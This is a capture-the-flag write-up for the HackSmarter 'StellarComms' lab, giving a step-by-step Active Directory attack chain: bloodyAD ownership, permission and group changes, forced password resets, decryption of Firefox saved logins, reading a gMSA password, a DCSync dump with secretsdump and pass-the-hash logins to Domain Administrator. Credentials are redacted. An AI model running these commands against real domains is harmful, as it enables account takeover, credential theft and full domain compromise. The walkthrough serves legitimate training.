---
title: "HackSmarter: StellarComms"
categories: ctf
tags: [active-directory, bloodhound, bloodyad, dacl, gmsa, dcsync]
ctf:
  platform: HackSmarter
  machine: StellarComms
  os: Active Directory
  foothold: junior.analyst DACL abuse to ops.controller
  privesc: gMSA read into DCSync as satlink-service$
summary: >-
  Starting from a foothold as `junior.analyst`, we abuse a chain of DACL misconfigurations mapped out in BloodHound to walk across the domain. WriteOwner and GenericAll over a group let us force a password reset on `ops.controller`, whose desktop holds Firefox credentials for `astro.researcher`. From there we abuse rights over `eng.payload`, read a gMSA password for `satlink-service$`, and use its DCSync privilege to dump the domain and log in as Domain Administrator.
---


* TOC
{:toc}

## Foothold as ops.controller

The note picks up from an initial foothold as `junior.analyst` with BloodHound already ingested. The graph shows that `junior.analyst` has control over the `stellarops-control` group, which we abuse step by step with [bloodyAD](https://github.com/CravateRouge/bloodyAD).

### WriteOwner: make ourselves the owner

We change the ownership of the target object `stellarops-control` to our controlled account `junior.analyst` so we gain full control over it. See [Grant ownership](https://www.thehacker.recipes/ad/movement/dacl/grant-ownership) on The Hacker Recipes.

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'junior.analyst' -p 'REDACTED' set owner 'stellarops-control' 'junior.analyst'
```

### GenericAll over the group

As owner we grant `junior.analyst` `GenericAll` over the `stellarops-control` group, giving us full control over the object and its attributes.

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'junior.analyst' -p 'REDACTED' add genericAll 'stellarops-control' 'junior.analyst'
```

### AddMember: join the group

With `GenericAll` over the group we add `junior.analyst` as a member to inherit its privileges. This abuse works when controlling an object that holds `GenericAll`, `GenericWrite`, `WriteProperty (Self-Membership)` or `AllExtendedRights` over the target group.

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'junior.analyst' -p 'REDACTED' add groupMember 'stellarops-control' 'junior.analyst'
```

### ForceChangePassword

Membership of `stellarops-control` grants us rights over `ops.controller`, so we reset that account's password to a known value and authenticate as the user. See [ForceChangePassword](https://www.thehacker.recipes/ad/movement/dacl/forcechangepassword).

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'junior.analyst' -p 'REDACTED' set password 'ops.controller' 'REDACTED'
```

We confirm the new credentials with NetExec against SMB on `DC-STELLAR`.

```
nxc smb DC-STELLAR.stellarcomms.local -u 'ops.controller' -p 'REDACTED' --shares
```

We then get an interactive session with evil-winrm and read the user flag at `C:\Users\ops.controller\Desktop\user.txt`.

```
evil-winrm -i DC-STELLAR.stellarcomms.local -u 'ops.controller' -p 'REDACTED'
```

## Access as astro.researcher

On the desktop of `ops.controller`, next to the flag, is an installer for Firefox 91.0 ESR. That hints at a Firefox profile, so we try to extract stored browser credentials. To decrypt a Firefox profile we need its `logins.json` and `key4.db` files. See this write-up on [harvesting browser credentials](https://apr4h.github.io/2019-12-20-Harvesting-Browser-Credentials/).

Firefox profiles live under `C:\Users\<user>\AppData\Roaming\Mozilla\Firefox\Profiles\<random>.default\`. We find two profiles, `67wyvfsfs.default` and `v8mn7ijj.default-esr`, and the ESR profile is populated:

```
C:\Users\ops.controller\AppData\Roaming\Mozilla\Firefox\Profiles
```

We download both files from the populated profile:

```
download key4.db
download logins.json
```

We decrypt them with [firepwd](https://github.com/lclevy/firepwd) and recover the credentials of `astro.researcher`:

```
python firepwd/firepwd-ng.py -d v8mn7ijj.default-esr
```

The credentials authenticate against SMB on `DC-STELLAR`:

```
nxc smb DC-STELLAR.stellarcomms.local -u 'astro.researcher' -p 'REDACTED' --shares
```

Back in BloodHound, the shortest path to Domain Admins runs from `astro.researcher`: we can move laterally via `astro.researcher`'s control over `eng.payload`, use `eng.payload` to read the gMSA password of `satlink-service$`, and then abuse `satlink-service$`'s DCSync right to compromise the domain. There is no path from `junior.analyst` directly to `astro.researcher`, which is why the Firefox pivot was necessary.

## Access as eng.payload

### GenericAll over eng.payload

We grant `astro.researcher` `GenericAll` over the `eng.payload` user, giving us full control to modify it.

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'astro.researcher' -p 'REDACTED' add genericAll 'eng.payload' 'astro.researcher'
```

### ForceChangePassword

With `GenericAll` we reset `eng.payload`'s password.

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'astro.researcher' -p 'REDACTED' set password 'eng.payload' 'REDACTED'
```

The new credentials authenticate against SMB on `DC-STELLAR`:

```
nxc smb DC-STELLAR.stellarcomms.local -u 'eng.payload' -p 'REDACTED' --shares
```

## Access as satlink-service$

### ReadGMSAPassword

`eng.payload` is listed in the `msDS-GroupMSAMembership` DACL of the gMSA account `satlink-service$`, so it is allowed to read the account's managed password. We query the `msDS-ManagedPassword` attribute to recover the NT hash. See [ReadGMSAPassword](https://www.thehacker.recipes/ad/movement/dacl/readgmsapassword).

```
bloodyAD --host DC-STELLAR.stellarcomms.local -d stellarcomms.local -u 'eng.payload' -p 'REDACTED' get object 'satlink-service$' --attr msDS-ManagedPassword
```

We authenticate against SMB with the recovered NT hash:

```
nxc smb DC-STELLAR.stellarcomms.local -u 'satlink-service$' -H '0123456789abcdef ...[truncated]' --shares
```

## Shell as Domain Administrator

`satlink-service$` holds DCSync rights, so we can simulate domain replication to dump credential material. DCSync issues a `DsGetNCChanges` request over the DRSUAPI (Directory Replication Service) RPC interface to replicate secrets, including the `krbtgt` keys and every account hash, from the domain controller. See [DCSync](https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync).

```
secretsdump -outputfile 'dcsync' -hashes :'0123456789abcdef ...[truncated]' -dc-ip DC-STELLAR.stellarcomms.local 'stellarcomms.local/satlink-service$@DC-STELLAR.stellarcomms.local'
```

The dump returns the NT hash of the Administrator account among others:

```
Administrator:500:aad3b435b51404ee ...[truncated]
krbtgt:502:aad3b435b51404ee ...[truncated]
```

We pass the Administrator hash to evil-winrm for a shell as Domain Administrator, and read the final flag at `C:\Users\Administrator\Desktop\root.txt`.

```
evil-winrm -i DC-STELLAR.stellarcomms.local -u 'Administrator' -H '0123456789abcdef ...[truncated]'
```

## References

- [The Hacker Recipes: DACL abuse](https://www.thehacker.recipes/ad/movement/dacl/)
- [The Hacker Recipes: ReadGMSAPassword](https://www.thehacker.recipes/ad/movement/dacl/readgmsapassword)
- [The Hacker Recipes: DCSync](https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
